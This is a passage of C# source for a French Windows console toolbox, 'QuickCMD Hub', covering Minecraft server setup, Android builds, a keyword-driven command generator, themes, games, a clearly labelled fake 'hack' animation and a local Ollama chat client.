                        Console.Write("Telechargement... ");
                        wc.DownloadFile(jarUrl,jar);
                        Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("OK"); Re();
                    } catch(Exception ex) { Console.WriteLine("ECHEC: "+ex.Message); }
                    Any();
                }
                else if(s=="2") {
                    if(!hasJar) { Console.WriteLine("  Telecharge d'abord le server.jar [1]."); Any(); continue; }
                    File.WriteAllText(svDir+"\\eula.txt","eula=true");
                    Console.WriteLine("  EULA acceptee.");
                    string startBat="@echo off\r\ntitle Minecraft Server\r\njava -Xmx1024M -Xms1024M -jar server.jar nogui\r\npause\r\n";
                    File.WriteAllText(svDir+"\\start.bat",startBat);
                    Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("  start.bat cree !"); Re();
                    Any();
                }
                else if(s=="3") {
                    if(!hasJar) { Console.WriteLine("  Telecharge d'abord le server.jar [1]."); Any(); continue; }
                    if(!hasEula&&!File.Exists(svDir+"\\eula.txt")) { Console.WriteLine("  Accepte d'abord l'EULA [2]."); Any(); continue; }
                    try {
                        Process.Start(new ProcessStartInfo{
                            FileName=svDir+"\\start.bat", WorkingDirectory=svDir,
                            UseShellExecute=true, WindowStyle=ProcessWindowStyle.Normal
                        });
                        Console.WriteLine("  Serveur lance ! (voir la fenetre start.bat)");
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
                else if(s=="4") {
                    try { Process.Start("explorer",svDir); } catch {}
                }
            }
        }
        static void RunFileCreator(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("CREATEUR FICHIERS");
            Console.Write("Chemin complet : ");string p=Console.ReadLine();if(string.IsNullOrWhiteSpace(p))return;
            try{File.WriteAllText(p,"");Console.WriteLine("Fichier cree : "+p);}catch(Exception ex){Console.WriteLine("Erreur: "+ex.Message);}Any();
        }
        static void RunDevInstall(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("INSTALL OUTILS DEV");
            string[] pkgs={"Microsoft.VisualStudioCode","Git.Git","OpenJS.NodeJS","Microsoft.WindowsSDK","Microsoft.DotNet.SDK.8"};
            Console.WriteLine("Installation des outils de developpement :\n");foreach(string p in pkgs){Console.Write("  "+p+" ... ");
                try{Process pw=Process.Start(new ProcessStartInfo{FileName="winget",Arguments="install -e --id "+p+" --accept-package-agreements --accept-source-agreements",UseShellExecute=true,WindowStyle=ProcessWindowStyle.Normal});if(pw!=null)pw.WaitForExit(60000);Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("OK");Re();}catch{Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("ERREUR");Re();}}Any();
        }

        static void RunAndroidBuild() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("COMPILER APK ANDROID");
            string proj = appDir + "\\..\\android";
            if (!Directory.Exists(proj)) { proj = Directory.GetCurrentDirectory() + "\\android"; }
            if (!Directory.Exists(proj)) { Console.WriteLine("  Dossier android/ introuvable.\n  Place le projet dans: "+appDir+"\\android"); Any(); return; }
            Console.WriteLine("  Projet: "+proj);
            string sdk = Environment.GetEnvironmentVariable("ANDROID_HOME");
            if (string.IsNullOrEmpty(sdk)) { sdk = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData) + "\\Android\\Sdk"; }
            if (!Directory.Exists(sdk)) { Console.WriteLine("  SDK Android introuvable dans: "+sdk); Any(); return; }
            Console.WriteLine("  SDK: "+sdk);
            string jdk = Environment.GetEnvironmentVariable("JAVA_HOME");
            if (string.IsNullOrEmpty(jdk)) {
                string[] jPaths = { Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)+"\\Programs\\Eclipse Adoptium", @"C:\Program Files\Java", @"C:\Program Files (x86)\Java" };
                foreach (string jp in jPaths) { if (Directory.Exists(jp)) { string[] jds = Directory.GetDirectories(jp); if (jds.Length > 0) { jdk = jds[0]; break; } } }
            }
            if (!Directory.Exists(jdk)) { Console.WriteLine("  JDK introuvable. Definir JAVA_HOME."); Any(); return; }
            Console.WriteLine("  JDK: "+jdk);
            File.WriteAllText(proj+"\\local.properties", "sdk.dir="+sdk.Replace("\\","\\\\")+"\n");
            // Download gradle-wrapper.jar if missing
            string wrapperJar = proj + "\\gradle\\wrapper\\gradle-wrapper.jar";
            if (!File.Exists(wrapperJar)) {
                Console.Write("\n  Telechargement gradle-wrapper.jar...");
                try {
                    Directory.CreateDirectory(proj + "\\gradle\\wrapper");
                    WebClient wc = new WebClient();
                    wc.DownloadFile("https://raw.githubusercontent.com/gradle/gradle/v8.3.0/gradle/wrapper/gradle-wrapper.jar", wrapperJar);
                    Console.WriteLine(" OK");
                } catch {
                    try {
                        WebClient wc2 = new WebClient();
                        wc2.DownloadFile("https://repo1.maven.org/maven2/org/gradle/gradle-wrapper/8.3/gradle-wrapper-8.3.jar", wrapperJar);
                        Console.WriteLine(" OK");
                    } catch (Exception ex2) {
                        Console.WriteLine(" ECHEC: "+ex2.Message+"\n  Telecharge-le manuellement depuis:\n  https://raw.githubusercontent.com/gradle/gradle/v8.3.0/gradle/wrapper/gradle-wrapper.jar\n  Place-le dans: "+wrapperJar);
                        Any(); return;
                    }
                }
            }
            Console.Write("\n  Compilation en cours...");
            ProcessStartInfo psi = new ProcessStartInfo(proj+"\\gradlew.bat", "assembleDebug") { WorkingDirectory=proj, UseShellExecute=false, RedirectStandardOutput=true, RedirectStandardError=true, CreateNoWindow=true };
            psi.EnvironmentVariables["JAVA_HOME"] = jdk;
            psi.EnvironmentVariables["ANDROID_HOME"] = sdk;
            try {
                using (Process p = Process.Start(psi)) {
                    string outText = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
                    p.WaitForExit(120000);
                    Console.WriteLine(" termine.\n");
                    string apk = proj + "\\app\\build\\outputs\\apk\\debug\\app-debug.apk";
                    if (File.Exists(apk)) {
                        Console.ForegroundColor = ConsoleColor.Green; Console.WriteLine("  [OK] APK cree: "+apk); Re();
                        Console.Write("\n  [O] Ouvrir dossier  [I] Installer sur appareil  [Enter] retour > ");
                        string a = Console.ReadLine().ToLower();
                        if (a == "o") Process.Start(new ProcessStartInfo{FileName="explorer",Arguments="/select,\""+apk+"\"",UseShellExecute=true});
                        else if (a == "i") { Process.Start(new ProcessStartInfo{FileName=sdk+"\\platform-tools\\adb.exe",Arguments="install -r \""+apk+"\"",UseShellExecute=true}); }
                    } else { Console.ForegroundColor=ConsoleColor.Red; Console.WriteLine("  [ERR] Echec compilation. Verifie les logs ci-dessous.\n"); Re(); }
                    string logFile = appDir+"\\logs\\android_build_"+DateTime.Now.ToString("yyyyMMdd_HHmmss")+".txt";
                    try { Directory.CreateDirectory(appDir+"\\logs"); File.WriteAllText(logFile, outText); Console.WriteLine("  Logs: "+logFile); } catch {}
                    Console.Write("\n  --- Sortie compilation (debut) ---\n");
                    if (outText.Length > 2000) outText = outText.Substring(outText.Length - 2000);
                    Console.WriteLine(outText);
                    Console.WriteLine("  --- Fin sortie ---");
                }
            } catch (Exception ex) { Console.WriteLine("\n  Erreur: "+ex.Message); }
            Any();
        }

        // ===== THEMES =====
        static void MenuThemes() {
            string[] items = new string[themes.Length+2];
            for(int i=0;i<themes.Length;i++) items[i]=themes[i].N;
            items[themes.Length]="[Fond personnalise RGB]";
            items[themes.Length+1]="[Image de fond (fichier)]";
            while(true) {
                int sel=MenuSelect("THEMES", items);
                if(sel<0) return;
                if(sel==themes.Length) { RunCustomBG(); continue; }
                if(sel==themes.Length+1) { RunBGImage(); continue; }
                curTheme=sel; Theme t=themes[curTheme]; t.custB=false; themes[curTheme]=t;
                Console.Clear(); DrawTitle(themes[curTheme].N);
                Console.WriteLine("\n  Theme change !\n");
                Any();
            }
        }
        static void RunCustomBG() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("FOND PERSONNALISE RGB");
            Console.WriteLine("  Entrez une couleur hex (ex: FF00FF, 003366, 1A1A2E)\n  ou 'exit' pour annuler.\n");
            Console.Write("  #");
            string input=Console.ReadLine(); if(string.IsNullOrWhiteSpace(input)||input.ToLower()=="exit") return;
            input=input.Trim().Replace("#","");
            int val; if(input.Length==6&&int.TryParse(input,System.Globalization.NumberStyles.HexNumber,null,out val)) {
                byte r=(byte)(val>>16), g=(byte)((val>>8)&255), b=(byte)(val&255);
                Theme t=themes[curTheme]; t.custB=true; t.cR=r; t.cG=g; t.cB=b;
                themes[curTheme]=t;
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("FOND PERSONNALISE");
                Console.WriteLine("\n  Fond change ! Couleur: #"+input);
            } else { Console.WriteLine("  Format invalide. Utilisez 6 chiffres hex (ex: FF0000 pour rouge)."); }
            Any();
        }
        static ConsoleColor RGBToCC(byte r,byte g,byte b) {
            int[] cR={0,0,0,0,128,128,128,192,128,0,0,0,255,255,255,255};
            int[] cG={0,0,128,128,0,0,128,192,128,0,255,255,0,0,255,255};
            int[] cB={0,128,0,128,0,128,0,192,128,255,0,255,0,255,0,255};
            int best=0,bestD=int.MaxValue;
            for(int i=0;i<16;i++){int dr=r-cR[i],dg=g-cG[i],db=b-cB[i],d=dr*dr+dg*dg+db*db;if(d<bestD){bestD=d;best=i;}}
            return (ConsoleColor)best;
        }
        static void RunBGImage() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("IMAGE DE FOND");
            if(bgPix!=null) {
                Console.WriteLine("  Fond actif : "+bgPath+"\n");
                Console.WriteLine("  [1] Changer d'image\n  [2] Enlever le fond\n  [0] Retour\n");
                char c=Console.ReadKey(true).KeyChar;
                if(c=='2') { bgPix=null; bgPath=""; ApplyTheme(themes[curTheme]); Console.Clear(); Console.WriteLine("  Fond enleve."); Any(); return; }
                if(c!='1') return;
            }
            Console.Write("  Chemin de l'image (jpg/png/bmp) : ");
            string path=Console.ReadLine(); if(string.IsNullOrWhiteSpace(path)) return;
            if(!File.Exists(path)) { Console.WriteLine("  Fichier introuvable."); Any(); return; }
            try {
                using(System.Drawing.Bitmap bmp=new System.Drawing.Bitmap(path)) {
                    int cols=Console.WindowWidth, rows=Console.WindowHeight;
                    using(System.Drawing.Bitmap scaled=new System.Drawing.Bitmap(bmp, cols, rows)) {
                        ConsoleColor[,] pix=new ConsoleColor[rows,cols];
                        for(int y=0;y<rows;y++)
                            for(int x=0;x<cols;x++) {
                                System.Drawing.Color c=scaled.GetPixel(x,y);
                                pix[y,x]=RGBToCC(c.R,c.G,c.B);
                            }
                        bgPix=pix; bgW=cols; bgH=rows; bgPath=path;
                        ApplyTheme(themes[curTheme]); Console.Clear();
                        Console.WriteLine("  Image de fond definie !\n  "+bgPath);
                        Any();
                    }
                }
            } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message+"\n  Essayez un autre format."); Any(); }
        }

        // ===== ABOUT =====
        static void ShowAbout() { ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("A PROPOS");
            Console.WriteLine("  QuickCMD Hub v6.0\n  Terminal multifonction Windows\n  C# (.NET 4.x)\n\n  100+ outils integres\n  8 themes\n  Systeme de login\n  OSINT / Renseignement\n  IA / Assistant\n  Cyberpunk / Futuriste\n  Toolbox / Multi-outils\n  USB / Portable\n  Reseau Fun\n  Creatifs / Simulations\n  Commandes cachees\n  Animations\n\n  Commandes cachees: H au menu\n");Any();
        }

        // ===== HIDDEN COMMANDS =====
        static void ShowHidden(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("COMMANDES CACHEES");
            Console.ForegroundColor=ConsoleColor.Yellow;Console.WriteLine("  Tapez au menu principal :\n");Console.ForegroundColor=ConsoleColor.Cyan;
            Console.WriteLine("    matrix   - Matrix Rain\n    hack     - Hack sequence\n    42       - Easter egg\n    root     - Root fake\n    beep     - Bruitages\n    coin     - Pile ou face\n    rickroll - Musique\n    linux    - Linux sim\n    ia       - Terminal IA\n    snake    - Jeu Snake\n    morpion  - Morpion\n    bios     - Faux BIOS\n    winupd   - Faux Windows Update\n    clean    - Clear\n");Re();Any();
        }
        static void HandleHiddenCmd(string input) {
            switch(input.ToLower().Trim()) {
                case "matrix":RunMatrixRain();break; case "hack":RunHackSeq();break; case "42":RunEasterEgg();break;
                case "root":Console.WriteLine("\n  ACCES REFUSE.\n");Thread.Sleep(1000);break; case "beep":PlayBeep(20);break;
                case "coin":Console.WriteLine("\n  ==> "+(rng.Next(2)==0?"PILE":"FACE")+" <==\n");Thread.Sleep(1000);break;
                case "rickroll":try{int[]n={262,262,294,262,349,330,262,262,294,262,392,349,262,262,523,440,349,330,294,494,494,440,349,392,349};foreach(int x in n)Console.Beep(x,200);}catch{}break;
                case "linux":RunLinuxSim();break; case "ia":RunTerminalIA();break; case "snake":RunSnake();break;
                case "morpion":RunMorpion();break; case "bios":RunFakeBIOS();break; case "winupd":RunFakeWinUpdate();break;
                case "clean":Console.Clear();break;
            }
        }
        static void RunHackSeq(){ApplyTheme(themes[curTheme]);Console.Clear();Console.ForegroundColor=ConsoleColor.Green;
            string[] l={"Initialisation...","Connexion distante...","Handshake OK.","Decryptage SSL...","Auth OK.","Acces niveau 2.","CVE-2024-XXXX...","Payload injecte.","Acces root !","Extraction:","  [OK] system32/config.dat","  [OK] user_data.db","Nettoyage...","Deconnexion.","","Termine. (simulation)"};
            foreach(string x in l){if(Console.KeyAvailable){Console.ReadKey(true);break;}Console.WriteLine("  "+x);Thread.Sleep(rng.Next(150,400));}Re();Any();
        }
        static void RunEasterEgg(){ApplyTheme(themes[curTheme]);Console.Clear();Console.ForegroundColor=ConsoleColor.Yellow;Console.WriteLine("\n  La reponse...");Thread.Sleep(800);
            Console.ForegroundColor=ConsoleColor.Cyan;Console.WriteLine("\n         42\n");Thread.Sleep(500);Console.ForegroundColor=ConsoleColor.DarkGray;
            Console.WriteLine("  'The Answer to the Ultimate Question of Life,\n   The Universe, and Everything.'\n     -- Douglas Adams\n");Re();Any();
        }

        // ===== UTILITY =====
        static void RunCmd(string c) { try{Process p=new Process();p.StartInfo=new ProcessStartInfo{FileName="cmd.exe",Arguments="/c "+c,UseShellExecute=false,RedirectStandardOutput=true,CreateNoWindow=true,StandardOutputEncoding=Encoding.Default};p.Start();Console.WriteLine(p.StandardOutput.ReadToEnd());p.WaitForExit();}catch(Exception ex){Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine(ex.Message);Re();} }
        static void RunCmdAdmin(string c) { try{Process p=Process.Start(new ProcessStartInfo{FileName="cmd.exe",Arguments="/c "+c,UseShellExecute=true,Verb="runas",WindowStyle=ProcessWindowStyle.Hidden});if(p!=null)p.WaitForExit(10000);}catch{} }

        // ===== LEGACY =====
        static void LaunchPlainCMD() {
            string bf=Path.Combine(Path.GetTempPath(),"QuickCMD_"+Guid.NewGuid().ToString("N")+".bat");
            using(StreamWriter sw=new StreamWriter(bf,false,Encoding.Default)){sw.WriteLine("@echo off");sw.WriteLine("title QuickCMD");sw.WriteLine("color 0A");sw.WriteLine("cls");sw.WriteLine("echo QuickCMD - Terminal classique");sw.WriteLine("echo Tapez 'exit' pour fermer.");}
            try{Process.Start(new ProcessStartInfo{FileName="cmd.exe",Arguments="/k \""+bf+"\"",UseShellExecute=true});}catch{}finally{try{if(File.Exists(bf))File.Delete(bf);}catch{}}
        }

        // ================================================================
        //  IA / ASSISTANT (NEW)
        // ================================================================
        static void MenuIA() {
            string[] items = {"Chatbot IA (questions tech)","Generateur de commandes","Lanceur intelligent d'apps","Assistant contexte tech","Chat Ollama (IA locale)","Configurer Ollama","Installer Ollama"};
            while(true) {
                int sel=MenuSelect("IA / ASSISTANT", items);
                if(sel<0) return;
                if(sel==0)RunChatbot(); else if(sel==1)RunCmdGenerator(); else if(sel==2)RunSmartLauncher(); else if(sel==3)RunTechAssistant();
                else if(sel==4)RunOllamaChat(); else if(sel==5)RunOllamaConfig(); else if(sel==6)RunOllamaInstall();
            }
        }

        static void RunChatbot() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("CHATBOT IA");
            Console.WriteLine("  Posez vos questions tech (tapez 'exit' pour quitter)\n");
            Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("  Vous> "); Re();
            string i=Console.ReadLine();
            while(i!=null&&i.ToLower()!="exit"){string q=i.ToLower().Trim();string rep="";
                Console.Write("  IA");for(int j=0;j<3;j++){Thread.Sleep(200);Console.Write(".");}Console.WriteLine();
                if(q.Contains("bonjour")||q.Contains("hello")||q.Contains("salut"))rep="Bonjour ! Comment puis-je vous aider ?";
                else if(q.Contains("ip")&&q.Contains("mon")){try{WebClient wc=new WebClient();wc.Headers.Add("User-Agent","QuickCMD");string ip=wc.DownloadString("http://api.ipify.org");rep="Votre IP publique : "+ip;}catch{rep="IP indisponible.";}}
                else if(q.Contains("cmd")||q.Contains("commande")||q.Contains("comment")){
                    if(q.Contains("dossier"))rep="Utilisez 'dir' pour lister, 'cd' pour naviguer.";
                    else if(q.Contains("ip"))rep="Utilisez 'ipconfig' pour voir votre IP, 'nslookup google.com' pour DNS.";
                    else if(q.Contains("wifi")||q.Contains("wi-fi"))rep="Utilisez 'netsh wlan show profiles' pour les profils.";
                    else if(q.Contains("process")||q.Contains("tache"))rep="Utilisez 'tasklist' pour lister, 'taskkill /PID XXXX' pour tuer.";
                    else if(q.Contains("port"))rep="Utilisez 'netstat -ano' pour les connexions actives.";
                    else rep="Precisez : ip, reseau, fichier, process...";
                }
                else if(q.Contains("reseau")||q.Contains("network")||q.Contains("internet"))rep="Aide : ipconfig, ping, tracert, nslookup, netsh. Menu Reseau du hub.";
                else if(q.Contains("systeme")||q.Contains("pc")||q.Contains("ordinateur"))rep="Infos : systeminfo, wmic cpu, wmic memorychip. Menu Systeme.";
                else if(q.Contains("merci")||q.Contains("thanks"))rep="De rien ! A votre service.";
                else if(q.Contains("qui")&&q.Contains("tu"))rep="Je suis QuickBot, assistant IA integre a QuickCMD Hub v6.0.";
                else rep="Je n'ai pas compris. Essayez : bonjour, ip, cmd, reseau, systeme, merci.";
                Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  Bot> "+rep);Re();
                Console.WriteLine();Console.ForegroundColor=ConsoleColor.Cyan;Console.Write("  Vous> ");Re();i=Console.ReadLine();
            }
        }

        static void RunCmdGenerator() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("GENERATEUR COMMANDES");
            Console.WriteLine("  Decrivez ce que vous voulez en francais. 'exit' pour quitter.\n");
            while(true){
                Console.ForegroundColor=ConsoleColor.Cyan;Console.Write("  > ");Re();
                string i=Console.ReadLine();if(i==null||i.ToLower()=="exit")break;string q=i.ToLower().Trim();string cmd="";
                if(q.Contains("liste")&&(q.Contains("fichier")||q.Contains("dossier")))cmd="dir";
                else if(q.Contains("ip")&&(q.Contains("voir")||q.Contains("montrer")||q.Contains("config")))cmd="ipconfig";
                else if(q.Contains("wifi")&&q.Contains("profil"))cmd="netsh wlan show profiles";
                else if(q.Contains("process")||q.Contains("programme")&&q.Contains("liste"))cmd="tasklist";
                else if(q.Contains("tuer")||q.Contains("kill")){Console.Write("  PID : ");string pid=Console.ReadLine();cmd="taskkill /PID "+pid;}
                else if(q.Contains("ping")||q.Contains("tester")&&q.Contains("connexion"))cmd="ping 8.8.8.8";
                else if(q.Contains("dns")&&q.Contains("vider"))cmd="ipconfig /flushdns";
                else if(q.Contains("nslookup")||q.Contains("dns")&&q.Contains("domaine")){Console.Write("  Domaine : ");string d=Console.ReadLine();cmd="nslookup "+d;}
                else if(q.Contains("systeme")||q.Contains("info"))cmd="systeminfo";
                else if(q.Contains("efface")||q.Contains("supprime")&&q.Contains("temp"))cmd="del /q/f/s %TEMP%\\*";
                else if(q.Contains("mac")||q.Contains("adresse"))cmd="getmac";
                else if(q.Contains("arret")||q.Contains("eteindre")||q.Contains("shutdown"))cmd="shutdown /s /t 30";
                else if(q.Contains("redemarre")||q.Contains("restart"))cmd="shutdown /r /t 30";
                else if(q.Contains("port")&&q.Contains("scan"))cmd="netstat -ano";
                else cmd="echo Commande non reconnue - essayez: liste fichiers, voir ip, wifi profils, ping, vider dns...";
                Console.ForegroundColor=ConsoleColor.Yellow;Console.WriteLine("\n  Commande recommandee :");Re();
                Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("    "+cmd);Re();
                Console.WriteLine("\n  [1] Copier (clip)  [2] Executer  [3] Ignorer\n");
                char ch=Console.ReadKey(true).KeyChar;
                if(ch=='1'){try{Process.Start(new ProcessStartInfo("cmd.exe","/c echo "+cmd+" | clip"){UseShellExecute=false});Console.WriteLine("  Copie !");}catch{}}
                else if(ch=='2'){RunCmd(cmd);}
                Console.WriteLine();
            }
        }

        static void RunSmartLauncher() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("LANCEUR INTELLIGENT");
            Console.WriteLine("  Tapez le nom d'une app (ex: chrome, vs code, discord). 'exit' pour quitter.\n");
            while(true){
                Console.ForegroundColor=ConsoleColor.Cyan;Console.Write("  Lancer> ");Re();
                string i=Console.ReadLine();if(i==null||i.ToLower()=="exit"||i=="")break;string q=i.ToLower().Trim();string found="";
                string[] paths={Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles),Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86),Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),Environment.GetFolderPath(Environment.SpecialFolder.UserProfile)+"\\AppData\\Local",Environment.GetFolderPath(Environment.SpecialFolder.UserProfile)+"\\AppData\\Roaming",@"C:\Program Files",@"C:\Program Files (x86)"};
                foreach(string bp in paths){if(!Directory.Exists(bp))continue;try{foreach(string exe in Directory.GetFiles(bp,"*.exe",SearchOption.AllDirectories)){string name=Path.GetFileNameWithoutExtension(exe).ToLower();if(name.Contains(q)){found=exe;break;}}}catch{}if(found!="")break;}
                if(found==""){
                    string[] known={@"C:\Program Files\Google\Chrome\Application\chrome.exe",@"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe",@"C:\Program Files\Mozilla Firefox\firefox.exe",@"C:\Program Files (x86)\Mozilla Firefox\firefox.exe",@"C:\Program Files\Microsoft VS Code\Code.exe",@"C:\Program Files (x86)\Microsoft VS Code\Code.exe"};
                    foreach(string k in known){if(File.Exists(k)&&Path.GetFileNameWithoutExtension(k).ToLower().Contains(q)){found=k;break;}}
                }
                if(found!=""){Console.WriteLine("  Lancement de "+Path.GetFileName(found)+"...");try{Process.Start(found);Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  OK !");Re();}catch(Exception ex){Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("  Erreur: "+ex.Message);Re();}}
                else{Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("  Aucune application trouvee pour '"+i+"'");Re();}
                Console.WriteLine();
            }
        }

        static void RunTechAssistant() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("ASSISTANT TECH");
            Console.WriteLine("  [1] Diagnostic rapide PC\n  [2] Conseils optimisation\n  [3] Securite de base\n  [4] Nettoyage systeme\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;
            if(c=='1'){
                Console.Clear();DrawTitle("DIAGNOSTIC RAPIDE");
                DrawSub("Systeme");Console.WriteLine("  OS: "+Environment.OSVersion);Console.WriteLine("  CPU: "+Environment.ProcessorCount+" coeurs");Console.WriteLine("  RAM proc: "+(Environment.WorkingSet/(1024*1024))+" Mo");
                DriveInfo sd=DriveInfo.GetDrives().FirstOrDefault(d=>d.IsReady&&d.Name=="C:\\");
                if(sd.Name!=null)Console.WriteLine("  C: "+(sd.TotalSize-sd.AvailableFreeSpace)/(1024L*1024*1024)+"/"+sd.TotalSize/(1024L*1024*1024)+" Go");
                DrawSub("Reseau");RunCmd("ping 8.8.8.8 -n 2");Console.WriteLine("\n  Conseil: ping > 100ms = verifiez connexion.");
            }else if(c=='2'){
                Console.Clear();DrawTitle("CONSEILS OPTIMISATION");
                Console.WriteLine("  [1] Plan Hautes Performances (menu Systeme)\n  [2] Nettoyez fichiers temp (menu Systeme)\n  [3] Desactivez demarrage inutile\n  [4] DNS rapide: 1.1.1.1\n  [5] Drivers a jour\n  [6] SFC /scannow");
            }else if(c=='3'){
                Console.Clear();DrawTitle("SECURITE DE BASE");
                Console.WriteLine("  [1] Mots de passe forts (menu Securite)\n  [2] Firewall Windows actif\n  [3] Netstat pour connexions\n  [4] Windows a jour\n  [5] Attention telechargements");
            }else if(c=='4'){
                Console.Clear();DrawTitle("NETTOYAGE SYSTEME");
                Console.Write("  Analyse");long total=0;int fc=0;
                string[] dirs={Path.GetTempPath(),Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)+"\\Temp"};
                foreach(string d in dirs){if(!Directory.Exists(d))continue;try{foreach(string f in Directory.GetFiles(d,"*",SearchOption.TopDirectoryOnly)){try{total+=new FileInfo(f).Length;fc++;}catch{}} }catch{}Console.Write(".");Thread.Sleep(200);}
                Console.WriteLine("\n  {0} fichiers, {1:F2} Mo nettoyables.",fc,total/(1024.0*1024.0));
                Console.WriteLine("\n  Utilisez Nettoyeur dans menu Systeme pour effacer.");
            }
            Any();
        }

        static void RunOllamaChat() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("OLLAMA CHAT - IA LOCALE");
            Console.Write("  Hote: "); Acc(); Console.Write(ollamaHost); Re();
            Console.Write("  |  Modele: "); Acc(); Console.Write(ollamaModel); Re();
            Console.Write("  |  "); Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("'exit' pour quitter  '/model' pour changer\n"); Re();
            try {
                WebClient wc2 = new WebClient(); wc2.Encoding = Encoding.UTF8; wc2.Headers.Add("Content-Type", "application/json");
                string pingResp = wc2.DownloadString(ollamaHost);
            } catch {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.Write("  "); Console.Write('\u2716'); Console.WriteLine("  Ollama inaccessible");
                Console.WriteLine("      Verifiez qu'Ollama tourne : ollama serve");
                Console.WriteLine("      Utilisez [6] Configurer pour changer l'hote/modele");
                Re(); Any(); return;
            }
            Console.Write("  "); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re();
            Console.WriteLine("  Connecte  |  Modele: " + ollamaModel);
            Console.WriteLine("  " + new string('\u2500',Console.WindowWidth-4));
            while(true) {
                Console.ForegroundColor = ConsoleColor.Cyan; Console.Write("  \u25b6 Vous> "); Re();
                string input = Console.ReadLine();
                if(input == null || input.ToLower() == "exit") break;
                if(input.ToLower() == "/model") {
                    Console.Write("  Modeles disponibles: llama3.2, mistral, gemma2, deepseek-coder, llama3.2-vision\n  > ");
                    string m = Console.ReadLine();
                    if(!string.IsNullOrWhiteSpace(m)) { ollamaModel = m.Trim(); Console.Write("  "); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.WriteLine("  Modele: " + ollamaModel); }
                    continue;
                }
                Console.Write("  "); Console.ForegroundColor=ConsoleColor.Magenta; Console.Write(ollamaModel); Re();
                Console.Write("  "); Console.Write("..."); Console.Write("   ");
                Thread.Sleep(2000);
                Console.WriteLine();
                try {
                    WebClient wc = new WebClient(); wc.Encoding = Encoding.UTF8; wc.Headers.Add("Content-Type", "application/json");
                    string json = "{\"model\":\"" + EscapeJson(ollamaModel) + "\",\"prompt\":\"" + EscapeJson(input) + "\",\"stream\":false}";
                    byte[] data = Encoding.UTF8.GetBytes(json);
                    byte[] result = wc.UploadData(ollamaHost + "/api/generate", "POST", data);
                    string resp = Encoding.UTF8.GetString(result);
                    int idx = resp.IndexOf("\"response\":\"");
                    if(idx >= 0) {
                        idx += 12; int end = idx;
                        while(end < resp.Length) {
                            if(resp[end] == '\\' && end + 1 < resp.Length) { end += 2; continue; }
                            if(resp[end] == '\"') break;
                            end++;
                        }
                        string answer = resp.Substring(idx, end - idx);
                        answer = DecodeJsonString(answer);
                        Console.ForegroundColor = ConsoleColor.Green; Console.Write("  \u25b6 "); Re();
                        WordWrap(answer,Console.WindowWidth-6,4);
                        Console.WriteLine();
                    } else {
                        int errIdx = resp.IndexOf("\"error\":\"");
                        if(errIdx >= 0) {
                            errIdx += 9; int eEnd = resp.IndexOf("\"", errIdx);
                            string err = resp.Substring(errIdx, eEnd - errIdx);
                            Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  \u2716 " + err); Re();
                        } else {
                            Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  \u2716 Reponse inattendue"); Re();
                        }
                    }
                } catch(Exception ex) {
                    Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  \u2716 Erreur: " + ex.Message); Re();
                }
                Console.WriteLine("  " + new string('\u2500',Math.Min(Console.WindowWidth-4,60)));
            }
        }

        static void WordWrap(string text, int maxWidth, int indent) {
            string pad=new string(' ',indent);
            string[] words=text.Split(' ');
            int lineLen=0;
            foreach(string w in words) {
                if(lineLen+w.Length+1>maxWidth&&lineLen>0) { Console.WriteLine(); Console.Write(pad); lineLen=0; }
                if(lineLen>0) { Console.Write(' '); lineLen++; }
                Console.Write(w); lineLen+=w.Length;
            }
        }

        static void ShowProgressBar(int pct, int total) {
            int barW=30;
            int filled=(int)((double)pct/total*barW);
            int top=Console.CursorTop-1;
            if(top<0) top=0;
            Console.SetCursorPosition(0,top);
            Console.Write("  [");
            Console.ForegroundColor=ConsoleColor.Cyan;
            for(int i=0;i<filled;i++) Console.Write('\u2588');
            Re();
            for(int i=filled;i<barW;i++) Console.Write('\u2591');
            Console.Write("] "+pct+"%   ");
        }

        static string EscapeJson(string s) {
            return s.Replace("\\", "\\\\").Replace("\"", "\\\"").Replace("\n", "\\n").Replace("\r", "\\r").Replace("\t", "\\t");
        }

        static string DecodeJsonString(string s) {
            StringBuilder sb = new StringBuilder();
            for(int i = 0; i < s.Length; i++) {
                if(s[i] == '\\' && i + 1 < s.Length) {
                    char next = s[i + 1];
